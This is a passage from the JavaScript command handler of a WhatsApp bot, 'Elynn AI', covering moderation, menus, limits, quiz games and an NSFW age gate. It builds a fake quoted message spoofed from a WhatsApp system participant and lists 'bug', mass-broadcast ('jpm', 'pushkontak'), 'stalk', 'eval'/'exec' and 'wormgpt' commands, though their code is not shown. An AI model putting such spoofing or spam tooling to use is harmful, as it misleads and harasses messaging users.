    [rawCmdRaw, ...argsRaw] = body.slice(prefix.length).trim().split(/ +/)
  } else if (_isNoPrefix) {
    [rawCmdRaw, ...argsRaw] = body.trim().split(/ +/)
  } else {
    rawCmdRaw = ''
    argsRaw = []
  }
  const [rawCmd, ...args] = [rawCmdRaw, ...argsRaw]
  const cmd = (rawCmd || '').toLowerCase()
  const text = args.join(' ')

  if (cmd && !isOwnerMsg && isAntiSpamEnabled()) {
    const spamKey = `${sender}:${cmd}`
    const now = Date.now()
    const last = Number(_commandSpamWindow.get(spamKey) || 0)
    const delay = Math.max(500, Number(config.spamDelay || 3000))
    if (now - last < delay) return
    _commandSpamWindow.set(spamKey, now)
  }

  const _banManagementCommands = new Set(['banfitur', 'listban', 'delban'])
  const _builtinCanonical = {
    profil: 'profile', inv: 'inventory', lb: 'leaderboard', berburu: 'hunt',
    kerja: 'work', claim: 'daily', beli: 'buy', toko: 'store', pakai: 'use',
    dungeons: 'dungeon', dungeonlist: 'dungeon', quests: 'quest', pets: 'petlist'
  }
  if (cmd && !_banManagementCommands.has(cmd)) {
    const canonicalCmd = _builtinCanonical[cmd] || cmd
    const banned = isFeatureBanned(canonicalCmd, isGroup(jid) ? jid : '') || isFeatureBanned(cmd, isGroup(jid) ? jid : '')
    if (banned) {
      await reply(sock, jid, `> ⛔ ꜰɪᴛᴜʀ \`${prefix}${canonicalCmd}\` ꜱᴇᴅᴀɴɢ ᴅɪʙʟᴏᴋɪʀ.`, msg)
      return
    }
  }
  const _rpgCommands = new Set(['rpgmenu', 'profile', 'profil', 'rpgprofile', 'stats', 'inventory', 'inv', 'heal', 'usepotion', 'use', 'pakai', 'upgradejob', 'claimrace', 'resetstats', 'skilltree', 'leaderboard', 'lb', 'adventure', 'dungeon', 'dungeons', 'dungeonlist', 'raid', 'bossfight', 'explore', 'hunt', 'travel', 'pvp', 'arena', 'towerofgod', 'mining', 'lumberjack', 'fishing', 'foraging', 'herbalism', 'farming', 'planting', 'harvest', 'slaughter', 'huntinggrounds', 'crafting', 'blacksmith', 'forge', 'dismantle', 'enchant', 'repair', 'socketgem', 'alchemy', 'brew', 'cook', 'rpgshop', 'store', 'buy', 'sell', 'blackmarket', 'auction', 'trade', 'gift', 'daily', 'weekly', 'monthly', 'tame', 'petlist', 'feedpet', 'evolvepet', 'petadventure', 'summonpet', 'mount', 'stable', 'trainpet', 'petstatus', 'guildcreate', 'createguild', 'guildjoin', 'guildaccept', 'guildleave', 'guildinfo', 'guildvault', 'guildwar', 'guildraid', 'marry', 'divorce', 'partner', 'quest', 'bounty', 'achievement', 'mission', 'storyline', 'work', 'latihan', 'ngaji', 'ngajistatus', 'topngaji'])
  if (cmd && _rpgCommands.has(cmd) && !isRpgEnabled()) {
    await reply(sock, jid, '> 🎮 ꜱɪꜱᴛᴇᴍ ʀᴘɢ ꜱᴇᴅᴀɴɢ ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ ᴏʟᴇʜ ᴏᴡɴᴇʀ.', msg)
    return
  }



  if (isAutoTypingEnabled()) {
    sock.sendPresenceUpdate('composing', jid).catch(() => {})
  }


  if (isGroup(jid)) {
    const pengaturanGrupSaatIni = penyimpananPengaturanGrup.get(jid) || { antilink: false, antiporno: false }


    if (pengaturanGrupSaatIni.antilink || pengaturanGrupSaatIni.antiporno) {
    const _groupInfoAutomod = await getGroupAdminInfo(sock, jid, sender, msg)
    const _botIsAdmin = _groupInfoAutomod?.isBotAdmin || false
    const _senderAdmin = _groupInfoAutomod?.isSenderAdmin || false
    const _senderActionJid = _groupInfoAutomod
      ? await getGroupParticipantActionJid(sock, _groupInfoAutomod.participants, sender)
      : sender

    if (pengaturanGrupSaatIni.antilink && !_senderAdmin && body && !body.startsWith(prefix)) {
      const linkRegex = /https?:\/\/(www\.)?[-a-zA-Z0-9@:%._+~#=]{1,256}\.[a-zA-Z0-9()]{1,6}\b([-a-zA-Z0-9()@:%_+.~#?&/=]*)/gi
      if (linkRegex.test(body) && _botIsAdmin) {
        await sock.sendMessage(jid, { delete: msg.key })
        await sock.groupParticipantsUpdate(jid, [_senderActionJid || sender], 'remove')
        await sock.sendMessage(jid, { text: `> 乂 *ᴀɴᴛɪ ʟɪɴᴋ ꜱʏꜱᴛᴇᴍ*\n> ⬡ ᴘᴇʟᴀɴɢɢᴀʀ : @${sender.split('@')[0]}\n> ⬡ ᴛɪɴᴅᴀᴋᴀɴ : ʜᴀᴘᴜꜱ ᴘᴇꜱᴀɴ & ᴋɪᴄᴋ\n> ⬡ ᴅɪꜱɪɴɪ ᴅɪʟᴀʀᴀɴɢ ᴍᴇɴɢɪʀɪᴍ ʟɪɴᴋ!\n> \n> ᴇʟʏɴɴ ᴀɪ`, mentions: [sender] })
        return
      }
    }

    if (pengaturanGrupSaatIni.antiporno && !_senderAdmin && msg.message?.imageMessage && _botIsAdmin) {
      try {
        const { downloadContentFromMessage } = await import('elynn-baileys')
        const stream = await downloadContentFromMessage(msg.message.imageMessage, 'image')
        let buf = Buffer.from([])
        for await (const chunk of stream) buf = Buffer.concat([buf, chunk])
        const imgUrl = await uploadToImgBB(buf)

        let terdeteksi = false
        let labelTerdeteksi = ''




        const checkRes = await axios.get(`https://api.cuki.biz.id/api/tools/nsfwcheck?apikey=${cukiApiKey}&url=${encodeURIComponent(imgUrl)}`)
        if (checkRes.data?.statusCode === 200) {
          const label = (checkRes.data.results.labelName || '').toLowerCase()
          const confidence = checkRes.data.results.confidence || 0
          if ((label.includes('porn') || label.includes('hentai') || label.includes('sexy')) && confidence >= 0.6) {
            terdeteksi = true
            labelTerdeteksi = `${label.toUpperCase()} (${(confidence * 100).toFixed(0)}%)`
          }
        }






        if (!terdeteksi && config.roboflowApiKey) {
          try {
            const rfRes = await axios.get('https://serverless.roboflow.com/anime-nsfw-detection-m3zu6/2', {
              params: { api_key: config.roboflowApiKey, image: imgUrl }
            })
            const predictions = rfRes.data?.predictions || []
            const eksplisitClasses = ['anus', 'pussy', 'dick', 'nipple', 'balls']
            const hitEksplisit = predictions.find(p => eksplisitClasses.includes((p.class || '').toLowerCase()) && p.confidence >= 0.5)
            if (hitEksplisit) {
              terdeteksi = true
              labelTerdeteksi = `${hitEksplisit.class.toUpperCase()} (${(hitEksplisit.confidence * 100).toFixed(0)}%) [roboflow]`
            }
          } catch (eRf) { console.error('antiporno layer2 (roboflow) error:', eRf.message) }
        }

        if (terdeteksi) {
          await sock.sendMessage(jid, { delete: msg.key })
          await sock.groupParticipantsUpdate(jid, [_senderActionJid || sender], 'remove')
          await sock.sendMessage(jid, { text: `> ᴀɴᴛɪ ᴘᴏʀɴᴏ ꜱʏꜱᴛᴇᴍ\n> ᴘᴇʟᴀɴɢɢᴀʀ : @${sender.split('@')[0]}\n> ᴅᴇᴛᴇᴋꜱɪ : ${labelTerdeteksi}\n> ᴛɪɴᴅᴀᴋᴀɴ : ʜᴀᴘᴜꜱ ɢᴀᴍʙᴀʀ & ᴋɪᴄᴋ\n> ɢʀᴜᴘ ɪɴɪ ʙᴇʀꜱɪʜ ᴅᴀʀɪ ᴋᴏɴᴛᴇɴ ɴꜱꜰᴡ!\n> \n> ᴇʟʏɴɴ ᴀɪ`, mentions: [sender] })
          return
        }
      } catch (e) { console.error('antiporno error:', e) }
    }
    }
  }

  try {
    const pushname = msg.pushName || 'User'


    {
      const _ts = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' })
      const _isGrp = jid.endsWith('@g.us')
      const _num = sender.split('@')[0]
      const W = 58
      const _R = (label, val, color = chalk.white) => {
        const visible = label.length + val.length
        return chalk.blue('║') + ' ' + chalk.gray(label) + color(val) + ' '.repeat(Math.max(0, W - 1 - visible)) + chalk.blue('║')
      }
      const _cmdLabel = `  ⚡  CMD — ${body.slice(0, 30)}  `
      const _tpad = Math.floor((W - _cmdLabel.length) / 2)
      console.log('')
      console.log(chalk.blue('╔' + '═'.repeat(W) + '╗'))
      console.log(chalk.blue('║') + chalk.bgBlue.white.bold(' '.repeat(_tpad) + _cmdLabel + ' '.repeat(W - _tpad - _cmdLabel.length)) + chalk.blue('║'))
      console.log(chalk.blue('╠' + '═'.repeat(W) + '╣'))
      console.log(_R('  🕐  Waktu   »  ', _ts,                        chalk.yellow))
      console.log(_R('  👤  User    »  ', `${pushname} (@${_num})`,   chalk.greenBright))
      console.log(_R('  💬  Chat    »  ', _isGrp ? `👥 Grup [${jid.slice(0,20)}...]` : `🔒 PM  [${jid}]`, chalk.magenta))
      console.log(_R('  📝  Pesan   »  ', body.slice(0, 40) + (body.length > 40 ? '…' : ''), chalk.white))
      console.log(chalk.blue('╚' + '═'.repeat(W) + '╝'))
      console.log('')
    }
    //---------------------[ WAKTU INDONESIA ] -----------------------\\

    const jakartaNow = new Date(
      new Date().toLocaleString('en-US', { timeZone: 'Asia/Jakarta' })
    )
    const hr = jakartaNow.getHours()
    const ucapan = hr < 4
      ? 'ꜱᴇʟᴀᴍᴀᴛ ᴍᴀʟᴀᴍ'
      : hr < 11
        ? 'ꜱᴇʟᴀᴍᴀᴛ ᴘᴀɢɪ'
        : hr < 15
          ? 'ꜱᴇʟᴀᴍᴀᴛ ꜱɪᴀɴɢ'
          : hr < 18
            ? 'ꜱᴇʟᴀᴍᴀᴛ ꜱᴏʀᴇ'
            : 'ꜱᴇʟᴀᴍᴀᴛ ᴍᴀʟᴀᴍ'

    const uptime = process.uptime()
    const days = Math.floor(uptime / 86400)
    const hours = Math.floor((uptime % 86400) / 3600)
    const minutes = Math.floor((uptime % 3600) / 60)
    const seconds = Math.floor(uptime % 60)
    const runtimeStr = `${days}ʜ ${hours}ᴊ ${minutes}ᴍ ${seconds}ᴅ`

    const rawMenuTimestamp = msg.messageTimestamp
    let menuTimestampSeconds = 0
    if (typeof rawMenuTimestamp === 'number') menuTimestampSeconds = rawMenuTimestamp
    else if (typeof rawMenuTimestamp?.toNumber === 'function') menuTimestampSeconds = rawMenuTimestamp.toNumber()
    else if (rawMenuTimestamp?.low != null) menuTimestampSeconds = Number(rawMenuTimestamp.low)
    else menuTimestampSeconds = Number(rawMenuTimestamp || 0)

    const menuTimestampMs = menuTimestampSeconds > 1e12
      ? menuTimestampSeconds
      : menuTimestampSeconds * 1000
    const calcPing = menuTimestampMs > 0
      ? Math.max(0, Date.now() - menuTimestampMs)
      : 0

    let allParticipants = []
    if (isGroup(jid)) {
      try {
        const groupMetadata = await sock.groupMetadata(jid)
        allParticipants = groupMetadata.participants.map(p => p.id)
      } catch (e) {
        allParticipants = [sender]
      }
    } else {
      allParticipants = [sender]
    }

    const now = new Date()
    const eventStart = new Date(now.getTime() - 60 * 60 * 1000)
    const eventEnd = new Date(now.getTime() + 24 * 60 * 60 * 1000)

    const fakeEventCombo = {
      key: {
        fromMe: false,
        participant: '0@s.whatsapp.net',
        remoteJid: jid,
      },
      message: {
        messageContextInfo: {
          messageSecret: Buffer.from(Array.from({ length: 32 }, () => Math.floor(Math.random() * 256)))
        },
        eventMessage: {
          name: `✦ ELYNN AI — 𝗔𝗖𝗧𝗜𝗩𝗘`,
          description: `🟢 ʀᴇᴀᴅʏ\n🚀 ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴇʟʏɴɴ`,
          startTime: Math.floor(eventStart.getTime() / 1000),
          endTime: Math.floor(eventEnd.getTime() / 1000),
          isCanceled: false,
          extraGuestsAllowed: true,
          location: {
            name: `ɪɴᴅᴏɴᴇꜱɪᴀ`,
            address: `ᴘʀɪᴠᴀᴛᴇ ꜱᴇʀᴠᴇʀ ʜᴏꜱᴛ`
          }
        }
      }
    }

const weatherCode = {
  0: "☀️ Cerah", 1: "🌤️ Cerah Berawan", 2: "⛅ Berawan", 3: "☁️ Mendung",
  45: "🌫️ Berkabut", 48: "🌫️ Kabut Tebal", 51: "🌦️ Gerimis", 61: "🌧️ Hujan Ringan",
  63: "🌧️ Hujan", 65: "⛈️ Hujan Lebat", 80: "🌦️ Hujan Lokal", 95: "⛈️ Badai Petir"
}

function weatherMenu() {
  return '𝘩𝘦𝘭𝘭𝘰 𝘵𝘩𝘦𝘳𝘦'
}

const headerTitle = `✦ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 ✦`

const infoSection = `╭───「 𝗛𝗘𝗔𝗗𝗘𝗥 𝗜𝗡𝗙𝗢 」
│ ⍟ ᴜꜱᴇʀ : ${pushname}
│ ⍟ ᴀᴄᴄᴇꜱꜱ : ${isOwnerMsg ? 'ᴏᴡɴᴇʀ' : 'ꜱᴛᴀɴᴅᴀʀᴅ'}
│ ⍟ ᴄᴏɴᴛᴀᴄᴛ : @${sender.split('@')[0]}
│ ⍟ ꜱᴇꜱꜱɪᴏɴ : ${ucapan}
│ ⍟ ʟᴀᴛᴇɴᴄʏ : ${calcPing} ᴍꜱ
│ ⍟ ᴜᴘᴛɪᴍᴇ : ${runtimeStr}
│ ⍟ ᴍᴏᴅᴇ : ${getBotMode().toLowerCase()}
╰────────────⬣

`

const userInfo = infoSection
const botInfo = ''
const buildMenuCategory = category => buildCategoryMenu({
  prefix,
  category,
  sourcePath: _SELF_FILE_PATH,
  pluginEntries: getExistingCategoryPlugins(category)
})

const listMain = buildMenuCategory('main')
const listRpg = buildMenuCategory('rpg')
const listBug = buildMenuCategory('bug')
const listGroup = buildMenuCategory('group')
const listPrimbon = buildMenuCategory('primbon')
const listMenfess = buildMenuCategory('menfess')
const listOwner = buildMenuCategory('owner')
const listAi = buildMenuCategory('ai')
const listBot = buildMenuCategory('bot')
const listDownloader = buildMenuCategory('downloader')
const listMaker = buildMenuCategory('maker')
const listCecan = buildMenuCategory('cecan')
const listEphoto = buildMenuCategory('ephoto')
const listSticker = buildMenuCategory('sticker')
const listCanvas = buildMenuCategory('canvas')
const listAnime = buildMenuCategory('anime')
const listJpm = buildMenuCategory('jpm')
const listPush = buildMenuCategory('push')
const listTools = buildMenuCategory('tools')
const listUtilitas = buildMenuCategory('utilitas')
const listGame = buildMenuCategory('game')
const listFun = buildMenuCategory('fun')
const listSearch = buildMenuCategory('search')
const listNsfw = buildMenuCategory('nsfw')
const listStalk = buildMenuCategory('stalk')
const listPanel = buildMenuCategory('panel')
const listDeploy = buildMenuCategory('deploy')
const listPremium = buildMenuCategory('premium')
const listVps = buildMenuCategory('vps')
const listStore = buildMenuCategory('bizstore')
const _listLainnyaRaw = buildMenuCategory('lainnya')
const listLainnya = _listLainnyaRaw.includes('belum ada fitur') ? '' : _listLainnyaRaw

const _plugNewCats = getNewCategories()
const _plugNewMenuTexts = _plugNewCats.map(cat => buildMenuCategory(cat.key)).join('')
const _plugNewMenuRows = _plugNewCats.map(cat => ({
  header: '𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜',
  title: `⪼ ${cat.label.toUpperCase()}`,
  id: `${prefix}plug_${cat.key}menu`,
  description: `ᴋᴀᴛᴇɢᴏʀɪ ${cat.label.toLowerCase()}`
}))

const sendAllMenu = async captionText => {
  const thumbnailData = await getFastMenuThumbnail()
  const menuWeather = weatherMenu()
  const btn2 = new ButtonV2(sock)

  const rawCaption = String(captionText || '')
  const menuDetails = rawCaption
    .replace(headerTitle, '')
    .replace(infoSection, '')
    .trim()

  btn2.setBody(
    `${infoSection}` +
      `𝙃𝙀𝙇𝙇𝙊, @${sender.split('@')[0]}\n` +
      `𝘤𝘩ᴏᴏ𝘴ᴇ 𝘵𝘩𝘦 𝘤𝘢ᴛ𝘦ɢᴏʀ𝘺 𝘰𝘳 𝘤𝘰𝘮𝘮𝘢𝘯𝘥 𝘺𝘰𝘶 𝘯𝘦𝘦ᴅ.`
  )

  btn2.setFooter(`${menuDetails}\n\n© ᴇʟʏɴɴ ᴀɪ • ɪᴛꜱᴇʟʏɴɴ.xʏᴢ`)
  btn2.setContextInfo({ mentionedJid: [sender] })
  btn2.setMedia({
    headerType: 6,
    locationMessage: {
      degreesLatitude: 0,
      degreesLongitude: 0,
      name: '✦ 𝘏𝘌𝘓𝘓𝘖 ✦',
      address: menuWeather,
      jpegThumbnail: thumbnailData
    }
  })

  btn2.addButton('◉ ᴘɪɴɢ', `${prefix}ping`)
  btn2.addButton('♛ ᴏᴡɴᴇʀ', `${prefix}owner`)
  await btn2.send(jid)
}


    const DAFTAR_EXEMPT = [
      'menu', 'allmenu', 'mainmenu', 'rpgmenu', 'groupmenu', 'primbonmenu', 'menfessmenu', 'funmenu',
      'ownermenu', 'aimenu', 'botmenu', 'downloadermenu', 'searchmenu', 'stalkmenu', 'nsfwmenu', 'makermenu', 'stickermenu', 'canvasmenu',
      'toolsmenu', 'gamemenu', 'ephotomenu', 'utilitasmenu', 'panelmenu', 'premiummenu', 'vpsmenu', 'jpmmenu', 'bugmenu',
      'daftar', 'ping', 'help', 'owner', 'runtime', 'prefix', 'menu',
      'addowner', 'delowner', 'listowner',
      'limit', 'setlimit', 'addlimit', 'dellimit', 'ceklimit', 'jedajpm', 'resumejpm', 'jpm', 'jpmtag', 'jpmch', 'jpmbl', 'jpmbllist', 'jpmblrm', 'setdelayjpm', 'listgc', 'listkontak', 'listchannel',
      'addch', 'admdch', 'listch', 'pushkontakmenu', 'pushkontak', 'pushkontak2', 'pushkontak3', 'jedapush', 'startpush', 'autopush', 'setdelaypush', 'settextpush',
      'onlydaftar', 'self', 'public', 'broadcast', 'bc', 'eval', 'exec',
      'restart', 'backup', 'autobackup', 'setbackup', 'similarity',
      'setprefix', 'javacheck', 'msgerror', 'tesfunc', 'tesquoted', 'fq',
      'addcase', 'updatecase', 'delcase', 'getcase', 'listcase', 'totalfitur', 'ttf'
    ]
    if (
      isOnlyDaftarEnabled() &&
      !DAFTAR_EXEMPT.includes(cmd) &&
      !isOwnerMsg &&
      !isRegistered(sender)
    ) {
      return reply(sock, jid, `> ⬣ ᴋᴀᴍᴜ ʙᴇʟᴜᴍ ᴛᴇʀᴅᴀꜰᴛᴀʀ!\n> ⬡ ᴅᴀꜰᴛᴀʀ ᴅᴜʟᴜ: \`${prefix}daftar nama|umur\`\n> ⬡ ᴄᴏɴᴛᴏʜ: \`${prefix}daftar Budi|20\``, msg)
    }


    const loadingEmojis = ['⏳','🔄','⚙️','🌀','🔃','💫','🛠️','🔮','⚡','🌊','🎯','🔥']
    const doneEmojis    = ['✅','⭐','🎉','💎','🚀','✨','💥','🏆','🎊','🌟']
    const reactLoading = async () => {
      const e = loadingEmojis[Math.floor(Math.random() * loadingEmojis.length)]
      try { await sock.sendMessage(msg.key.remoteJid, { react: { text: e, key: msg.key } }) } catch {}
    }
    reactDone = async () => {
      const e = doneEmojis[Math.floor(Math.random() * doneEmojis.length)]
      try { await sock.sendMessage(msg.key.remoteJid, { react: { text: e, key: msg.key } }) } catch {}
    }
    const noReactCmds = ['menu','help','allmenu','mainmenu','rpgmenu','groupmenu','primbonmenu','menfessmenu','ownermenu','aimenu','botmenu','downloadermenu','searchmenu','stalkmenu','nsfwmenu','makermenu','cecanmenu','ephotomenu','stickermenu','canvasmenu','toolsmenu','panelmenu','premiummenu','vpsmenu','bugmenu','ping','runtime','gamemenu','funmenu','totalfitur','ttf','prefix','jpmmenu','pushkontakmenu']


    const LIMIT_EXEMPT = [
      'menu', 'allmenu', 'mainmenu', 'rpgmenu', 'groupmenu', 'primbonmenu', 'menfessmenu', 'funmenu',
      'ownermenu', 'aimenu', 'botmenu', 'downloadermenu', 'searchmenu', 'stalkmenu', 'nsfwmenu', 'makermenu', 'stickermenu', 'canvasmenu',
      'toolsmenu', 'gamemenu', 'ephotomenu', 'utilitasmenu', 'panelmenu', 'premiummenu', 'vpsmenu', 'jpmmenu', 'bugmenu',
      'daftar', 'ping', 'help', 'owner', 'runtime', 'prefix',
      'addowner', 'delowner', 'listowner',
      'limit', 'setlimit', 'addlimit', 'dellimit', 'ceklimit', 'jedajpm', 'resumejpm', 'jpm', 'jpmtag', 'jpmch', 'jpmbl', 'jpmbllist', 'jpmblrm', 'setdelayjpm', 'listgc', 'listkontak', 'listchannel', 'onlydaftar',
      'addch', 'admdch', 'listch', 'pushkontakmenu', 'pushkontak', 'pushkontak2', 'pushkontak3', 'jedapush', 'startpush', 'autopush', 'setdelaypush', 'settextpush',
      'self', 'public', 'broadcast', 'bc', 'eval', 'exec', 'restart',
      'backup', 'autobackup', 'setbackup', 'similarity', 'setprefix',
      'javacheck', 'msgerror', 'tesfunc', 'tesquoted', 'fq',
      'addcase', 'updatecase', 'delcase', 'getcase', 'listcase', 'totalfitur', 'ttf',
      'curl', 'webtozip', '>'
    ]
    if (isLimitEnabled() && !isOwnerMsg && !LIMIT_EXEMPT.includes(cmd)) {
      const ok = useLimit(sender)
      if (!ok) {
        return reply(sock, jid, `> ⬣ ʟɪᴍɪᴛ ʜᴀʙɪꜱ! ᴋᴇᴛɪᴋ \`${prefix}ceklimit\` ᴜɴᴛᴜᴋ ᴄᴇᴋ ꜱɪꜱᴀ ʟɪᴍɪᴛ.`, msg)
      }
    }




    const _activeGame = getActiveGame(jid)
    if (_activeGame && isGroup(jid) && body && !body.startsWith(prefix)) {
      const _g = _activeGame
      const _userAns = body.trim()


      if (_g.blockAI && ['ai','gpt','geminipro','gemini25','gemini-pro','deepseek','naya','venice','wormgpt','aimuslim','powerbrain','notegpt','scipaper'].includes(cmd)) {
        return reply(sock, jid, `> ⬣ _ᴀɪ ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ ꜱᴇʟᴀᴍᴀ ɢᴀᴍᴇ ꜰᴀᴍɪʟʏ 100 ʙᴇʀʟᴀɴɢꜱᴜɴɢ!_`, msg)
      }

      if (_g.type === 'family100') {

        const _normAns = _userAns.toLowerCase().trim()
        const _match = _g.jawaban.find(j => {
          const nj = j.toLowerCase().trim()
          return _normAns === nj || _normAns.includes(nj) || nj.includes(_normAns)
        })

        if (_match && !_g.family.answered.includes(_match)) {

          _g.family.answered.push(_match)
          if (!_g.family.answerers[sender]) _g.family.answerers[sender] = 0
          _g.family.answerers[sender]++


          await reactSafe(sock, jid, msg.key, '✅')


          const _rw = rollReward('family100')
          const _expRes = addExp(sender, _rw.exp)
          addGold(sender, _rw.gold)


          const _canvas = await buildFamily100Canvas(_g.soal, _g.family.answered, _g.jawaban.length)
          const _lvlUpTxt = _expRes.leveled ? `\n> 🎉 *LEVEL UP!* → Level \`${_expRes.newLevel}\`` : ''
          await sock.sendMessage(jid, {
            image: _canvas,
            caption: `╭─[ ✅ *ʙᴇɴᴀʀ!* ]\n│ ⬡ @${sender.split('@')[0]} ᴍᴇɴᴇᴍᴜᴋᴀɴ: *${_match}*\n│ ⬡ ᴛᴇʀᴊᴀᴡᴀʙ: \`${_g.family.answered.length}/${_g.jawaban.length}\`\n│ ⬡ +${_rw.exp} ᴇxᴘ | +${_rw.gold} ᴋᴏɪɴ${_lvlUpTxt}\n╰─⬣`,
            mentions: [sender],
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: msg })


          if (_g.family.answered.length >= _g.jawaban.length) {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> 🏆 *ꜰᴀᴍɪʟʏ 100 ᴄʟᴇᴀʀ!* ꜱᴇᴍᴜᴀ ᴊᴀᴡᴀʙᴀɴ ᴅɪᴛᴇᴍᴜᴋᴀɴ! ɢɢ!` })
          }
        } else if (_match && _g.family.answered.includes(_match)) {

          await reactSafe(sock, jid, msg.key, '❌')
        } else {


          await reactSafe(sock, jid, msg.key, '❌')
        }
        return
      }


      if (!_g.type) {

      } else if (_g.type === 'ccsd') {

        const _userAnsRaw = _userAns.replace(/^[.\s]+/, '').trim().toLowerCase()
        const _ccsdKey = _userAnsRaw.charAt(0)
        if (!['a','b','c','d'].includes(_ccsdKey)) {

        } else if (_g.correctVoters.includes(sender) || _g.wrongVoters.includes(sender)) {

        } else if (_ccsdKey === _g.jawaban) {

          _g.correctVoters.push(sender)
          await reactSafe(sock, jid, msg.key, '✅')
          const _rw = _g.reward || rollReward('cc-sd')
          addExp(sender, _rw.exp)
          addGold(sender, _rw.gold)
          const _lvlUpRes = addExp(sender, 0)
          await sock.sendMessage(jid, {
            text: `> ✅ *@${sender.split('@')[0]} ʙᴇɴᴀʀ!*\n> ⬡ +${_rw.exp} ᴇxᴘ | +${_rw.gold} ᴋᴏɪɴ`,
            mentions: [sender],
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: msg })
        } else {

          _g.wrongVoters.push(sender)
          await reactSafe(sock, jid, msg.key, '❌')
        }
      } else {
        const _jawabanList = _g.jawabanArr || [_g.jawaban]
        const _benar = _jawabanList.some(j => isCorrect(_userAns, j))

        if (_benar) {

          clearGame(jid)

          await reactSafe(sock, jid, msg.key, '✅')

          const _rw = _g.reward || rollReward(_g.type)
          const _expAmt = _g.bonusExp || _rw.exp
          const _expRes = addExp(sender, _expAmt)
          addGold(sender, _rw.gold)

          const _lvlUpTxt = _expRes.leveled ? `\n> 🎉 *LEVEL UP!* → Level \`${_expRes.newLevel}\`` : ''
          const _canvas = await buildGameCanvas({
            theme: 'victory',
            emoji: '🎉',
            title: '𝗝𝗔𝗪𝗔𝗕𝗔𝗡 𝗕𝗘𝗡𝗔𝗥!',
            subtitle: `@${sender.split('@')[0]} berhasil menjawab`,
            lines: [
              { label: '✦ Jawaban', value: _g.jawaban },
              { label: '⚡ EXP', value: `+${_expAmt}` },
              { label: '💰 Koin', value: `+${_rw.gold}` }
            ]
          })

          await sock.sendMessage(jid, {
            image: _canvas,
            caption: `╭─[ ✅ *ʙᴇɴᴀʀ!* ]\n│ ⬡ @${sender.split('@')[0]} ᴍᴇɴᴊᴀᴡᴀʙ ᴅᴇɴɢᴀɴ ʙᴇɴᴀʀ!\n│ ⬡ ᴊᴀᴡᴀʙᴀɴ: *${_g.jawaban}*\n│ ⬡ +${_expAmt} ᴇxᴘ | +${_rw.gold} ᴋᴏɪɴ${_lvlUpTxt}\n╰─⬣`,
            mentions: [sender],
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: msg })

        } else {


          if (!_g.wrongCount) _g.wrongCount = {}
          if (!_g.wrongCount[sender]) _g.wrongCount[sender] = 0
          _g.wrongCount[sender]++

          await reactSafe(sock, jid, msg.key, '❌')


          if (_g.wrongCount[sender] >= 3) {
            const bully = getBullyLine(sender.split('@')[0])
            _g.wrongCount[sender] = 0
            await sock.sendMessage(jid, { text: `> 💀 *ꜱᴀʟᴀʜ ʟᴀɢɪ!*\n> ${bully}`, mentions: [sender] })
          }
        }
        return
      }
    }


    if (_activeGame && _activeGame.blockAI && ['ai','gpt','geminipro','gemini25','gemini-pro','deepseek','naya','venice','wormgpt','aimuslim','powerbrain','notegpt','scipaper'].includes(cmd)) {
      return reply(sock, jid, `> ⬣ _ᴀɪ ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ ꜱᴇʟᴀᴍᴀ ɢᴀᴍᴇ ꜰᴀᴍɪʟʏ 100 ʙᴇʀʟᴀɴɢꜱᴜɴɢ!_`, msg)
    }


    if (!_isCmd) return

    const nsfwSessionKey = `${jid}:${sender}`
    const requireNsfwAccess = async () => {
      if (jid.endsWith('@g.us')) {
        await reply(
          sock,
          jid,
          `> 🔞 *NSFW PRIVATE ONLY*\n> Fitur Nekopoi hanya dapat digunakan melalui chat pribadi bot.`,
          msg
        )
        return false
      }

      const registration = getRegistration(sender)
      const registeredAge = Number(registration?.age)
      if (Number.isFinite(registeredAge) && registeredAge < 18) {
        await reply(
          sock,
          jid,
          '> ⛔ *AKSES DITOLAK*\n> Data registrasi menunjukkan usia pengguna belum mencapai 18 tahun.',
          msg
        )
        return false
      }

      if (isAdultSessionVerified(nsfwSessionKey)) return true

      const gate = new Button(sock)
      gate.setTitle('🔞 𝗡𝗦𝗙𝗪 • 𝗔𝗚𝗘 𝗚𝗔𝗧𝗘')
      gate.setBody(
        `Fitur ini memuat konten dewasa dan hanya ditujukan untuk pengguna berusia 18 tahun ke atas.\n\n` +
        `Dengan menekan konfirmasi, kamu menyatakan telah berusia minimal 18 tahun.`
      )
      gate.setFooter(`${config.botName || 'Elynn AI'} • private access only`)
      gate.addReply('✅ 𝗦𝗔𝗬𝗔 𝟭𝟴+', `${prefix}nsfw18`)
      gate.addReply('↩️ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜', `${prefix}nsfwmenu`)
      await gate.send(jid, { quoted: msg })
      return false
    }


    if (cmd.startsWith('plug_') && cmd.endsWith('menu')) {
      const _plugCatKey = cmd.replace(/^plug_/, '').replace(/menu$/, '')
      const _plugMenuTxt = buildMenuCategory(_plugCatKey)
      if (_plugMenuTxt) {
        await sendAllMenu(`${headerTitle}${infoSection}${_plugMenuTxt}`)
        return
      }
    }

    switch (cmd) {

      //---------------------[ PING ] -----------------------\

case 'ping': {
  const sampleTargetMs = 70
  const cpuBefore = process.cpuUsage()
  const sampleStarted = performance.now()
  await new Promise(resolve => setTimeout(resolve, sampleTargetMs))
  const sampleElapsed = Math.max(1, performance.now() - sampleStarted)
  const cpuDelta = process.cpuUsage(cpuBefore)
  const cpuPercent = (((cpuDelta.user + cpuDelta.system) / 1000) / sampleElapsed * 100).toFixed(1)

  const memoryUsage = process.memoryUsage()
  const rss = (memoryUsage.rss / 1024 / 1024).toFixed(2)
  const heapUsed = (memoryUsage.heapUsed / 1024 / 1024).toFixed(2)

  const rawTimestamp = msg.messageTimestamp
  let timestampSeconds = 0
  if (typeof rawTimestamp === 'number') timestampSeconds = rawTimestamp
